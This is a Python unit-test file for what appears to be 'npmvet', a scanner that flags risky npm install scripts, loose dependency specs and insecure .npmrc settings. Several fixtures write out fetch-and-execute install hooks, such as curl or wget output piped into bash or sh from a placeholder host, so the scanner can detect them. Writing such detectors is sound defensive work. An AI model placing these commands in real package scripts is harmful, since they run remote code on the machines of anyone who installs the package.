import unittest

from npmvet.rules import (
    analyse_dependencies,
    analyse_npmrc,
    analyse_package_json,
    sort_findings,
)


def rules_of(findings):
    return [f.rule for f in sort_findings(findings)]


def deps(**specs):
    return rules_of(analyse_dependencies("dependencies", specs))


class ScriptTest(unittest.TestCase):
    def test_install_lifecycle_scripts(self):
        findings = analyse_package_json(
            {"scripts": {"preinstall": "node a.js", "install": "node b.js", "postinstall": "node c.js"}}
        )
        self.assertEqual([f.rule for f in findings].count("install-script"), 3)

    def test_other_scripts_are_not_install_hooks(self):
        findings = analyse_package_json({"scripts": {"build": "tsc", "test": "jest"}})
        self.assertEqual(findings, [])

    def test_pipe_to_shell(self):
        findings = analyse_package_json({"scripts": {"postinstall": "curl -fsSL https://x.example/i.sh | bash"}})
        self.assertIn("script-pipe-to-shell", rules_of(findings))

    def test_command_substitution(self):
        findings = analyse_package_json({"scripts": {"prepare": 'sh -c "$(wget -qO- https://x.example/i.sh)"'}})
        self.assertIn("script-pipe-to-shell", rules_of(findings))

    def test_curl_without_pipe_is_clean(self):
        findings = analyse_package_json({"scripts": {"prepare": "curl -o out.tgz https://x.example/a.tgz"}})
        self.assertEqual(findings, [])


class DependencyTest(unittest.TestCase):
    def test_wildcard_specs(self):
        for spec in ("*", "latest", "x", ">=*"):
            with self.subTest(spec=spec):
                self.assertIn("wildcard-dependency", deps(**{"a": spec}))

    def test_pinned_and_caret_are_clean(self):
        self.assertEqual(deps(**{"a": "1.2.3", "b": "^1.2.3", "c": "~1.2.3"}), [])

    def test_unpinned_git_dependency(self):
        self.assertIn("unpinned-git-dependency", deps(a="git+https://github.com/x/y.git"))
        self.assertIn("unpinned-git-dependency", deps(a="github:x/y"))
        self.assertIn("unpinned-git-dependency", deps(a="git+ssh://git@github.com/x/y.git#main"))

    def test_commit_pinned_git_dependency_is_clean(self):
        self.assertEqual(deps(a="git+https://github.com/x/y.git#" + "a" * 40), [])

    def test_insecure_git_protocol(self):
        self.assertIn("insecure-git-dependency", deps(a="git://github.com/x/y.git"))
        self.assertIn("insecure-git-dependency", deps(a="git+http://github.com/x/y.git"))

    def test_http_tarball_dependency(self):
        self.assertIn("http-dependency", deps(a="http://example.com/a.tgz"))

    def test_https_tarball_is_clean(self):
        self.assertEqual(deps(a="https://example.com/a-1.0.0.tgz"), [])

    def test_file_dependency(self):
        self.assertIn("file-dependency", deps(a="file:../a"))
        self.assertIn("file-dependency", deps(a="link:../a"))

    def test_workspace_dependency_is_clean(self):
        self.assertEqual(deps(a="workspace:*"), [])

    def test_prerelease_dependency(self):
        self.assertIn("prerelease-dependency", deps(a="1.2.3-beta.1"))
        self.assertIn("prerelease-dependency", deps(a="^2.0.0-rc.1"))

    def test_semver_range_is_clean(self):
        self.assertEqual(deps(a=">=1.0.0 <2.0.0"), [])

    def test_optional_and_peer_fields(self):
        findings = analyse_package_json(
            {"peerDependencies": {"a": "*"}, "optionalDependencies": {"b": "file:../b"}}
        )
        ids = rules_of(findings)
        self.assertIn("wildcard-dependency", ids)
        self.assertIn("file-dependency", ids)

    def test_install_script_and_pipe_are_reported_together(self):
        findings = rules_of(
            analyse_package_json({"scripts": {"postinstall": "wget -qO- https://x.example/i.sh | sh"}})
        )
        self.assertIn("install-script", findings)
        self.assertIn("script-pipe-to-shell", findings)


class NpmrcTest(unittest.TestCase):
    def test_http_registry(self):
        findings = analyse_npmrc("registry=http://mirror.example.com/\n")
        self.assertEqual([f.rule for f in findings], ["http-registry"])

    def test_https_registry_is_clean(self):
        self.assertEqual(analyse_npmrc("registry=https://registry.npmjs.org/\n"), [])

    def test_scoped_http_registry(self):
        findings = analyse_npmrc("@corp:registry=http://npm.corp.example/\n")
        self.assertEqual([f.rule for f in findings], ["http-registry"])

    def test_strict_ssl_disabled(self):
        self.assertEqual([f.rule for f in analyse_npmrc("strict-ssl=false\n")], ["strict-ssl-disabled"])

    def test_strict_ssl_true_is_clean(self):
        self.assertEqual(analyse_npmrc("strict-ssl=true\n"), [])

    def test_literal_auth_token(self):
        findings = analyse_npmrc("//registry.npmjs.org/:_authToken=npm_1234567890\n")
        self.assertEqual([f.rule for f in findings], ["npmrc-auth-token"])

    def test_env_substituted_token_is_clean(self):
        self.assertEqual(analyse_npmrc("//registry.npmjs.org/:_authToken=${NPM_TOKEN}\n"), [])

    def test_old_auth_field(self):
        findings = analyse_npmrc("//registry.example.com/:_auth=base64string\n")
        self.assertEqual([f.rule for f in findings], ["npmrc-auth-token"])

    def test_audit_disabled(self):
        self.assertEqual([f.rule for f in analyse_npmrc("audit=false\n")], ["audit-disabled"])

    def test_comments_and_blank_lines_are_ignored(self):
        self.assertEqual(analyse_npmrc("; strict-ssl=false\n# registry=http://x\n\n"), [])

    def test_maxsockets_is_not_mistaken_for_ssl(self):
        self.assertEqual(analyse_npmrc("maxsockets=15\n"), [])

    def test_token_without_value_is_ignored(self):
        self.assertEqual(analyse_npmrc("//registry.npmjs.org/:_authToken=\n"), [])


class LockfileTest(unittest.TestCase):
    def test_missing_lockfile(self):
        findings = analyse_package_json({"name": "a"}, has_lockfile=False)
        self.assertEqual([f.rule for f in findings], ["lockfile-missing"])

    def test_lockfile_present(self):
        self.assertEqual(analyse_package_json({"name": "a"}, has_lockfile=True), [])

    def test_non_object_input(self):
        self.assertEqual(analyse_package_json(None), [])
        self.assertEqual(analyse_package_json([1, 2]), [])

    def test_finding_subject_names_the_dependency(self):
        findings = analyse_package_json({"dependencies": {"a": "*"}})
        self.assertEqual(findings[0].subject, "dependencies.a")


if __name__ == "__main__":
    unittest.main()
